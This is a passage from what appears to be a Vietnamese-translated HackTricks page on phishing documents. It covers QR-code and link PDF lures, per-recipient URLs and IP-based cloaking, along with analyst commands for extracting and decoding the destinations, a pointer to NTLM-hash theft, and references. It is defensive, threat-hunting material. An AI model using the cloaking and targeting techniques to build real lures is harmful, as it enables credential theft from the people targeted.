Một tệp PDF không cần khai thác lỗ hổng mới có thể hữu ích. Các chiến dịch gần đây đặt **mã QR hoặc liên kết thông thường** trong một tài liệu trông vô hại, đưa phiên trình duyệt ra khỏi các biện pháp kiểm soát email và cá nhân hóa đích đến bằng địa chỉ người nhận. Microsoft đã ghi nhận các tệp PDF năm 2025 có URL mã QR riêng cho từng người nhận và dẫn đến hạ tầng đánh cắp thông tin đăng nhập RaccoonO365; một chuỗi tấn công song song dùng cơ chế kiểm soát theo IP/môi trường để trả về đường dẫn JavaScript/MSI cho những khách truy cập được chọn, nhưng trả về tệp PDF vô hại cho trình quét hoặc máy khách không được phép.<sup>[[10]](#references)</sup>

Hãy phân tích cả các thao tác PDF lẫn mã QR được hiển thị. Mã QR có thể được vẽ dưới dạng vector thay vì lưu thành hình ảnh có thể trích xuất, vì vậy hãy chuyển đổi từng trang thành ảnh raster bên cạnh việc trích xuất hình ảnh nhúng:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Kiểm tra các đích đến đã giải mã và những lần chuyển hướng từ một hệ thống phân tích biệt lập, không đăng nhập. Các đặc điểm hữu ích khi săn tìm gồm PDF chỉ có mã QR với phần nội dung email gần như trống, địa chỉ email của người nhận được nhúng trong tham số truy vấn, nhiều lần chuyển hướng qua các dịch vụ lưu trữ uy tín và nội dung trả về khác nhau tùy theo IP, vị trí địa lý, cookie, referrer hoặc user agent. So sánh các yêu cầu bằng các cấu hình được kiểm soát, vì một lần tải trong sandbox có thể chỉ nhận được nội dung nhử.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>Tệp Windows dùng để đánh cắp hàm băm NTLM

Xem trang về **các cách đánh cắp thông tin đăng nhập NTLM**:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [HTB Job – Macro LibreOffice → webshell IIS → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – Chiến dịch ZipLine: Cuộc tấn công lừa đảo tinh vi nhắm vào các công ty Hoa Kỳ](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Mã độc theo thời: Theo dõi thủ thuật của Dropping Elephant qua chuỗi trình tải mang chủ đề Trung Quốc](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [Chiếm quyền TypeLib – Kỹ thuật duy trì hiện diện COM mới (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – Trình tải PhantomVAI phát tán nhiều loại mã độc đánh cắp thông tin](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – Kỹ thuật giấu dữ liệu (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – Kỹ thuật làm rỗng tiến trình (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – Thực thi ủy nhiệm qua tiện ích nhà phát triển đáng tin cậy: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: Microsoft Management Console để xâm nhập ban đầu và né tránh phát hiện](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Blog Bảo mật Microsoft – Các tác nhân đe dọa lợi dụng mùa khai thuế để triển khai chiến dịch lừa đảo theo chủ đề thuế](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – Chuỗi phát tán UAT-11587 và cửa hậu Antino](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - BITTER mở rộng kho vũ khí với PapRAT](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn - lệnh ftp](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - Loại hành động tùy chỉnh 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - Các tùy chọn xử lý giá trị trả về của hành động tùy chỉnh](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - Gorbag: Orcs at the border (báo cáo chuyên đề)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [Nghiên cứu của ESET - Gorbag: Orcs at the border thu thập thông tin tình báo từ Ukraine](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
